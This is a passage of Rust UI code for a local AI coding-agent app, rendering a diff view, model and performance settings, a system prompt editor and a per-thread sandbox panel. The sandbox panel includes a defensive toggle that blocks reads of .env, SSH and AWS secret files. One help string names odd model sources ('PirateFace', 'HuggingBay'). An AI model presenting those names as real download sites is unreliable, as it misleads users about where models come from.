                        .min_w(0.0)
                        .px(8.0)
                        .py(2.5)
                        .gap(8.0)
                        .fill(if is_del {
                            t.diff_del_bg
                        } else {
                            Color::TRANSPARENT
                        })
                        .child(
                            text(left_ln)
                                .font(t.mono_xs())
                                .color(t.text_faint)
                                .w(24.0)
                                .align(Align::End)
                                .nowrap(),
                        )
                        .child(
                            text(if is_del { "-" } else { " " })
                                .font(t.mono_xs_bold())
                                .color(t.danger)
                                .nowrap(),
                        )
                        .child(
                            text(left_txt)
                                .font(t.mono_xs())
                                .color(if is_del { t.text } else { t.text_muted })
                                .grow(1.0)
                                .wrap(),
                        ),
                )
                .child(el().w(t.hairline_width).h_full().fill(t.border_subtle))
                .child(
                    row()
                        .grow(1.0)
                        .min_w(0.0)
                        .px(8.0)
                        .py(2.5)
                        .gap(8.0)
                        .fill(if is_add {
                            t.diff_add_bg
                        } else {
                            Color::TRANSPARENT
                        })
                        .child(
                            text(right_ln)
                                .font(t.mono_xs())
                                .color(t.text_faint)
                                .w(24.0)
                                .align(Align::End)
                                .nowrap(),
                        )
                        .child(
                            text(if is_add { "+" } else { " " })
                                .font(t.mono_xs_bold())
                                .color(t.success)
                                .nowrap(),
                        )
                        .child(
                            text(right_txt)
                                .font(t.mono_xs())
                                .color(if is_add { t.text } else { t.text_muted })
                                .grow(1.0)
                                .wrap(),
                        ),
                ),
        );
    }

    diff_table = diff_table.child(diff_rows);

    col()
        .key("view-worktrees")
        .grow(1.0)
        .min_w(0.0)
        .h_full()
        .min_h(0.0)
        .padding(24.0)
        .gap(16.0)
        .scroll(ScrollSpec::default())
        .child(view_header(
            t,
            "Worktrees & Diff Review",
            "Isolated git worktrees per thread with side-by-side line-numbered diff inspection",
            None,
        ))
        .child(wt_pills)
        .child(diff_table)
}

// ============================================================================
// PRODUCTION CONFIGURATION & SETTINGS PAGE
// ============================================================================

#[must_use]
pub fn render_settings_view(s: &SonicLinuxApp, t: &SonicTokens) -> El {
    let section_icon = |sec: SettingsSection| -> &'static Icon {
        match sec {
            SettingsSection::LocalLlm => &icons::WAVEFORM,
            SettingsSection::SystemPrompt => &icons::CODE,
            SettingsSection::Sandbox => &icons::SHIELD,
            SettingsSection::Projects => &icons::FOLDER,
            SettingsSection::Mcp => &icons::SERVER,
            SettingsSection::Appearance => &icons::APPEARANCE,
        }
    };

    // Left category rail inside Settings
    let mut nav_col = col()
        .w(210.0)
        .h_full()
        .pr(16.0)
        .gap(3.0)
        .border_sides([0.0, t.hairline_width, 0.0, 0.0], t.border_subtle)
        .child(
            text("Configuration")
                .font(t.text_xs_bold())
                .color(t.text_faint)
                .px(8.0)
                .pb(6.0),
        );

    for sec in SettingsSection::ALL {
        let active = s.settings_section == sec;
        nav_col = nav_col.child(
            row()
                .key(format!("settings-tab-{}", sec.slug()))
                .role("button")
                .label(sec.label())
                .focusable(true)
                .cursor(Cursor::Pointer)
                .w_full()
                .px(9.0)
                .py(7.5)
                .gap(8.5)
                .radius(8.0)
                .continuous_corners()
                .fill(if active {
                    t.surface_active
                } else {
                    Color::TRANSPARENT
                })
                .hover(t.hover)
                .center_y()
                .on_press(move |app: &mut SonicLinuxApp| app.settings_section = sec)
                .child(svg_icon(
                    section_icon(sec),
                    14.0,
                    if active { t.accent } else { t.text_muted },
                ))
                .child(
                    text(sec.label())
                        .font(if active {
                            t.text_sm_bold()
                        } else {
                            t.text_sm()
                        })
                        .color(if active { t.text } else { t.text_muted })
                        .truncate(),
                ),
        );
    }

    nav_col = nav_col
        .child(
            row()
                .key("settings-open-soul-editor")
                .role("button")
                .label("Open SOUL.md Persona Editor")
                .focusable(true)
                .cursor(Cursor::Pointer)
                .w_full()
                .mt(6.0)
                .px(9.0)
                .py(7.5)
                .gap(8.5)
                .radius(8.0)
                .continuous_corners()
                .fill(t.panel_subtle)
                .border(t.hairline_width, t.border_subtle)
                .hover(t.hover)
                .center_y()
                .on_press(|app: &mut SonicLinuxApp| app.set_center_view(CenterView::Soul))
                .child(svg_icon(&icons::BRAIN, 14.0, t.accent))
                .child(
                    text("SOUL.md Persona")
                        .font(t.text_sm_bold())
                        .color(t.text)
                        .truncate(),
                ),
        )
        .child(
            col()
                .w_full()
                .pt(16.0)
                .px(8.0)
                .gap(4.0)
                .child(text("Config file").font(t.text_2xs()).color(t.text_faint))
                .child(
                    text("~/.sonic/config.toml")
                        .font(t.mono_xs())
                        .color(t.text_muted)
                        .truncate(),
                ),
        );

    let detail = match s.settings_section {
        SettingsSection::LocalLlm => render_settings_local_llm(s, t),
        SettingsSection::SystemPrompt => render_settings_system_prompt(s, t),
        SettingsSection::Sandbox => render_settings_sandbox(s, t),
        SettingsSection::Projects => render_settings_projects(s, t),
        SettingsSection::Mcp => super::opencode_views::render_settings_mcp(s, t),
        SettingsSection::Appearance => render_settings_appearance(s, t),
    };

    let save_label = match &s.config_saved_at {
        Some(ts) => format!("Saved ({ts})"),
        None => "Save settings".to_owned(),
    };

    let top_bar = view_header(
        t,
        "Settings",
        "Manage local models, speed and memory placement, per-chat safety rules, and project folders",
        Some(
            row()
                .gap(8.0)
                .center_y()
                .child(icon_pill_button(
                    t,
                    "settings-refresh-daemons",
                    "Check local server",
                    &icons::REFRESH,
                    false,
                    false,
                    |app: &mut SonicLinuxApp| app.refresh_local_daemons(),
                ))
                .child(icon_pill_button(
                    t,
                    "settings-save-config",
                    save_label,
                    &icons::CHECK,
                    false,
                    true,
                    |app: &mut SonicLinuxApp| app.save_config_to_disk(),
                )),
        ),
    );

    let mut root_col = col()
        .key("view-settings")
        .grow(1.0)
        .min_w(0.0)
        .h_full()
        .min_h(0.0)
        .padding(24.0)
        .gap(16.0)
        .child(top_bar);

    if let Some(ref notice) = s.last_notice {
        let is_err = notice.to_ascii_lowercase().contains("failed")
            || notice.to_ascii_lowercase().contains("could not");
        root_col = root_col.child(
            row()
                .key("settings-notice-banner")
                .w_full()
                .px(12.0)
                .py(8.0)
                .radius(8.0)
                .continuous_corners()
                .fill(if is_err {
                    t.danger_subtle
                } else {
                    t.success_subtle
                })
                .border(
                    t.hairline_width,
                    if is_err {
                        t.danger.alpha(0.4)
                    } else {
                        t.success.alpha(0.4)
                    },
                )
                .justify_between()
                .center_y()
                .child(
                    row()
                        .gap(8.0)
                        .center_y()
                        .child(svg_icon(
                            if is_err {
                                &icons::WARNING
                            } else {
                                &icons::CIRCLE_CHECK
                            },
                            14.0,
                            if is_err { t.danger } else { t.success },
                        ))
                        .child(text(notice.clone()).font(t.text_xs()).color(t.text)),
                )
                .child(
                    row()
                        .key("settings-dismiss-notice")
                        .role("button")
                        .label("Dismiss notice")
                        .focusable(true)
                        .cursor(Cursor::Pointer)
                        .padding(4.0)
                        .radius(5.0)
                        .hover(t.hover)
                        .on_press(|app: &mut SonicLinuxApp| app.last_notice = None)
                        .child(svg_icon(&icons::CLOSE, 12.0, t.text_muted)),
                ),
        );
    }

    root_col.child(
        row()
            .w_full()
            .grow(1.0)
            .min_h(0.0)
            .gap(20.0)
            .child(nav_col)
            .child(
                col()
                    .grow(1.0)
                    .min_w(0.0)
                    .h_full()
                    .min_h(0.0)
                    .scroll(ScrollSpec::default())
                    .child(col().w_full().max_w(780.0).gap(16.0).child(detail)),
            ),
    )
}

fn render_settings_local_llm(s: &SonicLinuxApp, t: &SonicTokens) -> El {
    let eng = &s.config.engine;
    let vram_ratio = if s.runtime.vram_total_gib > 0.0 {
        (s.runtime.vram_used_gib / s.runtime.vram_total_gib) as f32
    } else {
        0.0
    };

    // Live local engine readout in plain English
    let telemetry_strip = row()
        .w_full()
        .gap(10.0)
        .child(metric_tile(
            t,
            "Current speed",
            format!("{:.1} tok/s", s.runtime.decode_tok_per_sec),
            Tone::Accent,
        ))
        .child(metric_tile(
            t,
            "GPU memory used",
            format!(
                "{:.2} / {:.1} GB",
                s.runtime.vram_used_gib, s.runtime.vram_total_gib
            ),
            Tone::Info,
        ))
        .child(metric_tile(
            t,
            "Privacy",
            "100% Local".to_owned(),
            Tone::Success,
        ));

    // Plain-English Download or Point to Local Model bar
    let install_bar = row()
        .w_full()
        .px(12.0)
        .py(8.0)
        .gap(8.0)
        .radius(10.0)
        .continuous_corners()
        .fill(t.composer_bg)
        .border(t.hairline_width, t.border_strong)
        .center_y()
        .child(svg_icon(&icons::DOWNLOAD, 15.0, t.accent))
        .child(
            text_input(&s.model_install_input, t.mono_sm())
                .key("cfg-model-install-input")
                .label("Search model to download or paste local path")
                .grow(1.0)
                .fill(Color::TRANSPARENT)
                .color(t.text)
                .placeholder(
                    "Search a model to download (e.g. gemma 4) or paste a local .gguf path...",
                    t.text_faint,
                )
                .on_edit(edit_access(|app: &mut SonicLinuxApp| {
                    &mut app.model_install_input
                }))
                .on_submit(|app: &mut SonicLinuxApp, _tx| app.install_model_from_input()),
        )
        .child(pill_button(
            t,
            "cfg-model-open-local",
            "Use local file...",
            false,
            false,
            |app: &mut SonicLinuxApp| app.open_onboarding(OnboardingTab::LocalPath),
        ))
        .child(pill_button(
            t,
            "cfg-model-install-btn",
            "Browse & download",
            false,
            true,
            |app: &mut SonicLinuxApp| app.install_model_from_input(),
        ));

    // Real local model roster (verified on disk — never shows fake models)
    let mut model_rows = col()
        .w_full()
        .radius(10.0)
        .continuous_corners()
        .fill(t.panel_subtle)
        .border(t.hairline_width, t.border_subtle);

    if s.config.local_models.is_empty() {
        model_rows = model_rows.child(
            row()
                .w_full()
                .px(16.0)
                .py(18.0)
                .justify_between()
                .center_y()
                .gap(12.0)
                .child(
                    col()
                        .grow(1.0)
                        .min_w(0.0)
                        .gap(3.0)
                        .child(
                            text("No local models configured yet")
                                .font(t.text_sm_bold())
                                .color(t.text),
                        )
                        .child(
                            text("Download a model from Hugging Face, OpenFace, PirateFace, or HuggingBay — or point Sonic at an existing model folder.")
                                .font(t.text_xs())
                                .color(t.text_faint)
                                .wrap(),
                        ),
                )
                .child(
                    pill_button(
                        t,
                        "settings-open-onboarding",
                        "Set up model",
                        false,
                        true,
                        |app: &mut SonicLinuxApp| app.open_onboarding(OnboardingTab::Download),
                    )
                    .shrink_by(0.0),
                ),
        );
    } else {
        for (idx, m) in s.config.local_models.iter().enumerate() {
            let active = s.model_loaded && idx == s.active_model_idx;
            let is_last = idx + 1 == s.config.local_models.len();
            let mods = m.module_summary();
            let size_label = sonic_agentd::format_bytes_human(m.size_bytes);
            let meta = match &m.quant {
                Some(q) => format!("{q} · {size_label} · {}", m.path),
                None => format!("{} · {size_label} · {}", m.format.to_uppercase(), m.path),
            };
            let mut mod_badges = row().gap(4.0).center_y();
            for tag in mods {
                mod_badges = mod_badges.child(micro_badge(t, tag, Tone::Success));
            }
            model_rows = model_rows.child(
                row()
                    .key(format!("settings-model-{idx}"))
                    .w_full()
                    .px(14.0)
                    .py(10.0)
                    .gap(10.0)
                    .justify_between()
                    .center_y()
                    .fill(if active {
                        t.surface_active
                    } else {
                        Color::TRANSPARENT
                    })
                    .border_sides(
                        [0.0, 0.0, if is_last { 0.0 } else { t.hairline_width }, 0.0],
                        t.border_subtle,
                    )
                    .child(
                        col()
                            .grow(1.0)
                            .min_w(0.0)
                            .gap(2.0)
                            .child(
                                row()
                                    .gap(8.0)
                                    .center_y()
                                    .child(svg_icon(
                                        &icons::SONIC_MARK_ICON,
                                        14.0,
                                        if active { t.accent } else { t.text_faint },
                                    ))
                                    .child(
                                        text(m.name.clone())
                                            .font(t.mono_sm())
                                            .color(t.text)
                                            .truncate(),
                                    )
                                    .child(mod_badges),
                            )
                            .child(text(meta).font(t.text_2xs()).color(t.text_faint).truncate()),
                    )
                    .child(
                        row()
                            .gap(6.0)
                            .center_y()
                            .child(if active {
                                row()
                                    .gap(6.0)
                                    .center_y()
                                    .child(if s.runtime.server_online {
                                        row()
                                            .gap(6.0)
                                            .center_y()
                                            .child(micro_badge(t, "Running", Tone::Success))
                                            .child(pill_button(
                                                t,
                                                format!("settings-model-reload-{idx}"),
                                                "Reload",
                                                false,
                                                false,
                                                |app: &mut SonicLinuxApp| {
                                                    app.save_config_to_disk();
                                                    app.start_loading_active_model(None);
                                                },
                                            ))
                                    } else if s.engine_load.phase.is_loading() {
                                        row().child(micro_badge(
                                            t,
                                            format!(
                                                "{} {:.0}%",
                                                s.engine_load.phase.label(),
                                                s.engine_load.progress_pct
                                            ),
                                            Tone::Accent,
                                        ))
                                    } else {
                                        row().child(pill_button(
                                            t,
                                            format!("settings-model-start-{idx}"),
                                            "Start engine",
                                            false,
                                            true,
                                            |app: &mut SonicLinuxApp| {
                                                app.save_config_to_disk();
                                                app.start_loading_active_model(None);
                                            },
                                        ))
                                    })
                                    .child(pill_button(
                                        t,
                                        format!("settings-model-unload-{idx}"),
                                        "Unload",
                                        false,
                                        false,
                                        |app: &mut SonicLinuxApp| app.unload_active_model(),
                                    ))
                            } else {
                                pill_button(
                                    t,
                                    format!("settings-model-swap-{idx}"),
                                    if s.model_loaded { "Swap" } else { "Load" },
                                    false,
                                    false,
                                    move |app: &mut SonicLinuxApp| {
                                        app.load_or_swap_model(idx);
                                        app.start_loading_active_model(None);
                                    },
                                )
                            })
                            .child(pill_button(
                                t,
                                format!("settings-model-rm-{idx}"),
                                "Remove",
                                false,
                                false,
                                move |app: &mut SonicLinuxApp| app.remove_local_model(idx),
                            )),
                    ),
            );
        }
    }

    // Plain-English Memory Compression selector
    let mut kv_row = row().gap(4.0).center_y();
    for kv in KvQuantMode::ALL {
        kv_row = kv_row.child(pill_button(
            t,
            format!("cfg-kv-{}", kv.label()),
            kv.label(),
            eng.kv_quant == kv,
            false,
            move |app: &mut SonicLinuxApp| app.config.engine.kv_quant = kv,
        ));
    }

    // Explicit 4-tier GPU / RAM / NVMe offload & streaming selector
    let mut offload_row = row().gap(4.0).flex_wrap().center_y();
    for tier in GpuOffloadTier::ALL {
        offload_row = offload_row.child(pill_button(
            t,
            format!("cfg-offload-{}", tier.engine_tier_arg()),
            tier.label(),
            eng.gpu_offload == tier,
            false,
            move |app: &mut SonicLinuxApp| app.config.engine.gpu_offload = tier,
        ));
    }

    let mut tier_guide = col()
        .w_full()
        .px(14.0)
        .py(10.0)
        .gap(5.0)
        .border_sides([0.0, 0.0, t.hairline_width, 0.0], t.border_subtle);
    for tier in GpuOffloadTier::ALL {
        let selected = eng.gpu_offload == tier;
        tier_guide = tier_guide.child(
            row()
                .key(format!("cfg-tier-desc-{}", tier.engine_tier_arg()))
                .w_full()
                .gap(8.0)
                .center_y()
                .child(micro_badge(
                    t,
                    format!("--tier {}", tier.engine_tier_arg()),
                    if selected {
                        Tone::Accent
                    } else {
                        Tone::Neutral
                    },
                ))
                .child(
                    text(format!("{} — {}", tier.label(), tier.description()))
                        .font(if selected {
                            t.text_xs_bold()
                        } else {
                            t.text_xs()
                        })
                        .color(if selected { t.text } else { t.text_faint })
                        .grow(1.0)
                        .min_w(0.0)
                        .wrap(),
                ),
        );
    }

    let style_label = if eng.temperature < 0.1 {
        "Exact"
    } else if eng.temperature < 0.4 {
        "Balanced"
    } else {
        "Creative"
    };

    // Plain-English Speed, Thinking & 4-Tier Memory controls table
    let perf_card = col()
        .w_full()
        .radius(10.0)
        .continuous_corners()
        .fill(t.panel_subtle)
        .border(t.hairline_width, t.border_subtle)
        .child(setting_row(
            t,
            "Thinking / Reasoning Mode",
            "Default Off for direct, fast replies with zero thought-tag leakage; toggle On per session anytime",
            toggle_pill(
                t,
                "cfg-thinking-toggle",
                eng.enable_thinking,
                |app: &mut SonicLinuxApp| {
                    let next = !app.config.engine.enable_thinking;
                    app.set_default_enable_thinking(next);
                },
            ),
            false,
        ))
        .child(setting_row(
            t,
            "Fast Mode",
            "Predicts multiple words ahead for maximum local typing speed",
            toggle_pill(
                t,
                "cfg-mtp-toggle",
                s.speed_mode,
                |app: &mut SonicLinuxApp| {
                    app.toggle_speed_mode();
                    app.config.engine.speculative_mtp_tree = app.speed_mode;
                },
            ),
            false,
        ))
        .child(setting_row(
            t,
            "Offload / Streaming Tier",
            "Choose explicitly where weights & KV cache live and stream",
            offload_row,
            false,
        ))
        .child(tier_guide)
        .child(setting_row(
            t,
            "Memory compression",
            "Shrinks conversation memory so bigger models fit comfortably",
            kv_row,
            false,
        ))
        .child(setting_row(
            t,
            "GPU acceleration",
            "Use hardware fast-paths to eliminate pauses between tokens",
            toggle_pill(
                t,
                "cfg-cuda-graphs",
                eng.cuda_graphs && eng.flash_attention,
                |app: &mut SonicLinuxApp| {
                    let next =
                        !(app.config.engine.cuda_graphs && app.config.engine.flash_attention);
                    app.config.engine.cuda_graphs = next;
                    app.config.engine.flash_attention = next;
                },
            ),
            false,
        ))
        .child(setting_row(
            t,
            "Conversation memory",
            "How much recent code and chat Sonic keeps in working memory",
            pill_button(
                t,
                "cfg-ctx-window",
                format!("{}k words", eng.context_window_k),
                true,
                false,
                |app: &mut SonicLinuxApp| app.cycle_context_window(),
            ),
            false,
        ))
        .child(setting_row(
            t,
            "Parallel helpers",
            "How many background coding helpers can run at the same time",
            pill_button(
                t,
                "cfg-max-streams",
                format!("{} at once", eng.max_concurrent_streams),
                true,
                false,
                |app: &mut SonicLinuxApp| app.cycle_concurrent_streams(),
            ),
            false,
        ))
        .child(setting_row(
            t,
            "Max output length",
            "Maximum tokens per reply before stopping (8,192 recommended for long code & explanations)",
            pill_button(
                t,
                "cfg-max-output-tokens",
                format!("{} tokens", eng.max_output_tokens),
                true,
                false,
                |app: &mut SonicLinuxApp| app.cycle_max_output_tokens(),
            ),
            false,
        ))
        .child(setting_row(
            t,
            "Vision projector (mmproj)",
            "Load companion vision weights (~1 GB extra VRAM); keep Off for maximum 128K text speed",
            toggle_pill(
                t,
                "cfg-vision-projector",
                eng.load_vision_projector,
                |app: &mut SonicLinuxApp| {
                    app.config.engine.load_vision_projector =
                        !app.config.engine.load_vision_projector;
                },
            ),
            false,
        ))
        .child(setting_row(
            t,
            "Writing style",
            "Exact (0.0) unlocks full MTP-Tree speed; Balanced / Creative enable sampling",
            pill_button(
                t,
                "cfg-temperature",
                style_label,
                true,
                false,
                |app: &mut SonicLinuxApp| app.cycle_temperature(),
            ),
            false,
        ))
        .child(setting_row(
            t,
            "Auto-format on edit",
            "Automatically run rustfmt, biome/prettier, ruff, gofmt, or clang-format after agent file edits",
            toggle_pill(
                t,
                "cfg-llm-auto-format",
                s.config.auto_format_on_edit,
                |app: &mut SonicLinuxApp| {
                    app.config.auto_format_on_edit = !app.config.auto_format_on_edit;
                },
            ),
            false,
        ))
        .child(setting_row(
            t,
            "Completion sound chime",
            "Play a subtle local chime when a long turn finishes or asks a question",
            toggle_pill(
                t,
                "cfg-llm-completion-sound",
                s.config.completion_sound,
                |app: &mut SonicLinuxApp| {
                    app.config.completion_sound = !app.config.completion_sound;
                },
            ),
            true,
        ));

    let endpoints_card = surface_card(t)
        .child(
            text("Local server status (127.0.0.1 only)")
                .font(t.text_sm_bold())
                .color(t.text),
        )
        .child(kv_pair(
            t,
            "Local AI engine",
            &format!(
                "{} ({})",
                s.runtime.server_url,
                if s.runtime.server_online {
                    "running"
                } else {
                    "standby"
                }
            ),
            if s.runtime.server_online {
                Tone::Success
            } else {
                Tone::Neutral
            },
        ))
        .child(kv_pair(
            t,
            "Local tools server",
            &format!(
                "{} ({})",
                s.runtime.agentd_url,
                if s.runtime.agentd_online {
                    "running"
                } else {
                    "standby"
                }
            ),
            if s.runtime.agentd_online {
                Tone::Success
            } else {
                Tone::Neutral
            },
        ))
        .child(
            row()
                .w_full()
                .justify_between()
                .center_y()
                .child(
                    text("GPU memory usage")
                        .font(t.text_xs())
                        .color(t.text_muted),
                )
                .child(progress_meter(t, vram_ratio, Tone::Accent)),
        );

    let auto_tune_card = render_auto_tune_card(s, t, "settings-llm-autotune");
    let sonic_convert_card = render_sonic_format_converter_card(s, t);

    col()
        .key("settings-panel-local-llm")
        .w_full()
        .gap(16.0)
        .child(telemetry_strip)
        .child(auto_tune_card)
        .child(
            col()
                .w_full()
                .gap(8.0)
                .child(
                    text("Install or download a model")
                        .font(t.text_sm_bold())
                        .color(t.text),
                )
                .child(install_bar),
        )
        .child(
            col()
                .w_full()
                .gap(8.0)
                .child(
                    text("Installed models (load, swap, or unload)")
                        .font(t.text_sm_bold())
                        .color(t.text),
                )
                .child(model_rows),
        )
        .child(
            col()
                .w_full()
                .gap(8.0)
                .child(
                    text("Speed & memory controls")
                        .font(t.text_sm_bold())
                        .color(t.text),
                )
                .child(perf_card),
        )
        .child(sonic_convert_card)
        .child(endpoints_card)
}

fn render_settings_system_prompt(s: &SonicLinuxApp, t: &SonicTokens) -> El {
    let prompt_customized = s.is_system_prompt_customized();
    let prompt_tokens_est = (s.system_prompt_editor.text.len() / 4).max(1);
    let system_prompt_card = col()
        .key("settings-system-prompt-card")
        .w_full()
        .padding(16.0)
        .gap(12.0)
        .radius(12.0)
        .continuous_corners()
        .fill(t.panel_subtle)
        .border(t.hairline_width, t.border_strong)
        .child(
            row()
                .w_full()
                .justify_between()
                .center_y()
                .gap(8.0)
                .child(
                    row()
                        .gap(8.0)
                        .center_y()
                        .child(svg_icon(&icons::CODE, 15.0, t.accent))
                        .child(
                            text("Base System Prompt (OpenCode Default)")
                                .font(t.text_sm_bold())
                                .color(t.text),
                        )
                        .child(micro_badge(
                            t,
                            if prompt_customized {
                                "Customized"
                            } else {
                                "OpenCode Default"
                            },
                            if prompt_customized {
                                Tone::Warning
                            } else {
                                Tone::Accent
                            },
                        ))
                        .child(micro_badge(
                            t,
                            format!("~{prompt_tokens_est} tok"),
                            Tone::Neutral,
                        )),
                )
                .child(
                    row()
                        .gap(6.0)
                        .shrink_by(0.0)
                        .center_y()
                        .child(pill_button(
                            t,
                            "cfg-system-prompt-reset",
                            "Reset to OpenCode Default",
                            false,
                            false,
                            |app: &mut SonicLinuxApp| {
                                app.reset_system_prompt_to_opencode_default();
                            },
                        ))
                        .child(pill_button(
                            t,
                            "cfg-system-prompt-save",
                            "Save prompt",
                            false,
                            true,
                            |app: &mut SonicLinuxApp| {
                                app.save_system_prompt_from_editor();
                            },
                        )),
                ),
        )
        .child(
            text("Derived from OpenCode's default coding-agent prompt. Supports `${SONIC_TOOL_GUIDANCE}`, `${WORKSPACE}`, and `${SANDBOX_POLICY}` template placeholders; layered cleanly below SOUL.md.")
                .font(t.text_xs())
                .color(t.text_muted)
                .wrap(),
        )
        .child(
            col()
                .w_full()
                .min_h(340.0)
                .max_h(520.0)
                .padding(14.0)
                .radius(10.0)
                .fill(t.code_bg)
                .border(t.hairline_width, t.border_strong)
                .scroll(ScrollSpec::default())
                .child(
                    text_input(&s.system_prompt_editor, t.mono_sm())
                        .key("cfg-system-prompt-editor")
                        .label("Customizable OpenCode base system prompt")
                        .w_full()
                        .min_h(310.0)
                        .fill(Color::TRANSPARENT)
                        .color(t.text)
                        .placeholder("Customize Sonic's base OpenCode system prompt...", t.text_faint)
                        .on_edit(edit_access(|app: &mut SonicLinuxApp| {
                            &mut app.system_prompt_editor
                        })),
                ),
        );

    let placeholders_card = surface_card(t)
        .child(
            text("Template placeholders & layering")
                .font(t.text_sm_bold())
                .color(t.text),
        )
        .child(kv_pair(
            t,
            "${SONIC_TOOL_GUIDANCE}",
            "Injects live sandbox permissions, blast-radius limits, and all 18 local tools",
            Tone::Accent,
        ))
        .child(kv_pair(
            t,
            "${WORKSPACE}",
            "Active project working directory (or No project selected)",
            Tone::Info,
        ))
        .child(kv_pair(
            t,
            "${SANDBOX_POLICY}",
            "One-line summary of the current thread's filesystem & internet rules",
            Tone::Neutral,
        ))
        .child(kv_pair(
            t,
            "Quick shortcut",
            "Type `/prompt` in any chat composer to jump straight here",
            Tone::Success,
        ));

    col()
        .key("settings-panel-system-prompt")
        .w_full()
        .gap(16.0)
        .child(system_prompt_card)
        .child(placeholders_card)
}

fn render_settings_sandbox(s: &SonicLinuxApp, t: &SonicTokens) -> El {
    let sb = &s.config.sandbox;
    let thread_policy = s.active_thread_policy();
    let global_policy = &s.default_thread_policy;
    let thread_scope = s.current_thread_scope_label();

    // =========================================================================
    // SECTION 1: CURRENT THREAD SETTINGS (scoped exclusively to active/draft thread)
    // =========================================================================
    let mut thread_fs_row = row().gap(4.0).flex_wrap().center_y();
    for preset in FilesystemAccessPreset::ALL {
        thread_fs_row = thread_fs_row.child(pill_button(
            t,
            format!("cfg-sb-thread-fs-{}", preset.short_label().to_lowercase()),
            preset.label(),
            thread_policy.filesystem_preset == preset,
            false,
            move |app: &mut SonicLinuxApp| app.set_thread_filesystem_preset(preset),
        ));
    }

    let mut thread_net_row = row().gap(4.0).flex_wrap().center_y();
    for net in ThreadNetworkPolicy::ALL {
        thread_net_row = thread_net_row.child(pill_button(
            t,
            format!("cfg-sb-tnet-{}", net.short_label().to_lowercase()),
            net.label(),
            thread_policy.network == net,
            false,
            move |app: &mut SonicLinuxApp| app.set_thread_network_policy(net),
        ));
    }

    let mut allowed_dirs_card = col()
        .w_full()
        .radius(10.0)
        .continuous_corners()
        .fill(t.panel_subtle)
        .border(t.hairline_width, t.border_subtle);

    if thread_policy.allowed_dirs.is_empty() {
        allowed_dirs_card = allowed_dirs_card.child(
            row().w_full().px(14.0).py(12.0).child(
                text("No extra folders mounted for this thread yet — select a project or click Browse folder.")
                    .font(t.text_xs())
                    .color(t.text_faint),
            ),
        );
    } else {
        for (idx, rule) in thread_policy.allowed_dirs.iter().enumerate() {
            let is_last = idx + 1 == thread_policy.allowed_dirs.len();
            allowed_dirs_card = allowed_dirs_card.child(
                row()
                    .key(format!("cfg-sb-dir-{idx}"))
                    .w_full()
                    .px(14.0)
                    .py(10.0)
                    .gap(10.0)
                    .justify_between()
                    .center_y()
                    .border_sides(
                        [0.0, 0.0, if is_last { 0.0 } else { t.hairline_width }, 0.0],
                        t.border_subtle,
                    )
                    .child(
                        col()
                            .grow(1.0)
                            .min_w(0.0)
                            .gap(1.0)
                            .child(
                                text(rule.short_name())
                                    .font(t.text_xs_bold())
                                    .color(t.text)
                                    .truncate(),
                            )
                            .child(
                                text(rule.path.clone())
                                    .font(t.mono_xs())
                                    .color(t.text_faint)
                                    .truncate(),
                            ),
                    )
                    .child(
                        row()
                            .gap(6.0)
                            .shrink_by(0.0)
                            .center_y()
                            .child(pill_button(
                                t,
                                format!("cfg-sb-dir-rw-{idx}"),
                                if rule.writable {
                                    "Read & Write"
                                } else {
                                    "Read only"
                                },
                                rule.writable,
                                false,
                                move |app: &mut SonicLinuxApp| app.toggle_thread_dir_writable(idx),
                            ))
                            .child(pill_button(
                                t,
                                format!("cfg-sb-dir-rm-{idx}"),
                                "Remove",
                                false,
                                false,
                                move |app: &mut SonicLinuxApp| app.remove_thread_allowed_dir(idx),
                            )),
                    ),
            );
        }
    }

    let add_dir_bar = row()
        .w_full()
        .px(12.0)
        .py(8.0)
        .gap(8.0)
        .radius(10.0)
        .continuous_corners()
        .fill(t.composer_bg)
        .border(t.hairline_width, t.border_strong)
        .center_y()
        .child(svg_icon(&icons::FOLDER_ADD_LEFT, 15.0, t.accent))
        .child(
            text_input(&s.sandbox_dir_input, t.mono_sm())
                .key("cfg-sb-dir-input")
                .label("Allow folder for current thread")
                .grow(1.0)
                .fill(Color::TRANSPARENT)
                .color(t.text)
                .placeholder(
                    "Paste folder path to allow for this thread...",
                    t.text_faint,
                )
                .on_edit(edit_access(|app: &mut SonicLinuxApp| {
                    &mut app.sandbox_dir_input
                }))
                .on_submit(|app: &mut SonicLinuxApp, _tx| {
                    app.add_thread_allowed_dir_from_input();
                }),
        )
        .child(
            row()
                .key("cfg-sb-dir-browse")
                .role("button")
                .label("Browse folder")
                .focusable(true)
                .cursor(Cursor::Pointer)
                .px(9.0)
                .py(5.0)
                .gap(5.0)
                .radius(7.0)
                .fill(t.panel_subtle)
                .border(t.hairline_width, t.border_strong)
                .hover(t.hover)
                .center_y()
                .on_press(|_app: &mut SonicLinuxApp, tx: &mut Tx| {
                    let opts = FileDialogOptions {
                        title: "Choose Folder to Allow for Current Thread".into(),
                        ..Default::default()
                    };
                    tx.open_folder(opts, |app: &mut SonicLinuxApp, res, _| match res {
                        Ok(Some(path)) => {
                            app.add_thread_allowed_dir(&path.display().to_string(), true);
                        }
                        Ok(None) => {}
                        Err(err) => {
                            app.last_notice = Some(format!("Folder picker error: {err}"));
                        }
                    });
                })
                .child(svg_icon(&icons::FOLDER, 12.5, t.accent))
                .child(
                    text("Browse folder...")
                        .font(t.text_xs_bold())
                        .color(t.text)
                        .nowrap(),
                ),
        )
        .child(pill_button(
            t,
            "cfg-sb-dir-add",
            "Allow folder",
            false,
            true,
            |app: &mut SonicLinuxApp| app.add_thread_allowed_dir_from_input(),
        ));

    let thread_rules_card = col()
        .w_full()
        .radius(10.0)
        .continuous_corners()
        .fill(t.panel_subtle)
        .border(t.hairline_width, t.border_subtle)
        .child(setting_row(
            t,
            "Filesystem access preset",
            thread_policy.filesystem_preset.description(),
            thread_fs_row,
            false,
        ))
        .child(setting_row(
            t,
            "Internet access",
            thread_policy.network.description(),
            thread_net_row,
            false,
        ))
        .child(setting_row(
            t,
            "Hide .env, SSH & AWS secrets",
            "Block secret file reads in this thread even under relaxed filesystem presets",
            toggle_pill(
                t,
                "cfg-sb-thread-secrets",
                thread_policy.block_secrets,
                |app: &mut SonicLinuxApp| app.toggle_thread_block_secrets(),
            ),
            true,
        ));

    let thread_scope_section = col()
        .key("settings-sandbox-current-thread")
        .w_full()
        .padding(14.0)
        .gap(12.0)
        .radius(12.0)
        .continuous_corners()
        .fill(t.panel)
        .border(t.hairline_width, t.accent.alpha(0.35))
        .child(
            row()
                .w_full()
                .justify_between()
                .center_y()
                .gap(8.0)
                .child(
                    row()
                        .gap(8.0)
                        .center_y()
                        .min_w(0.0)
                        .grow(1.0)
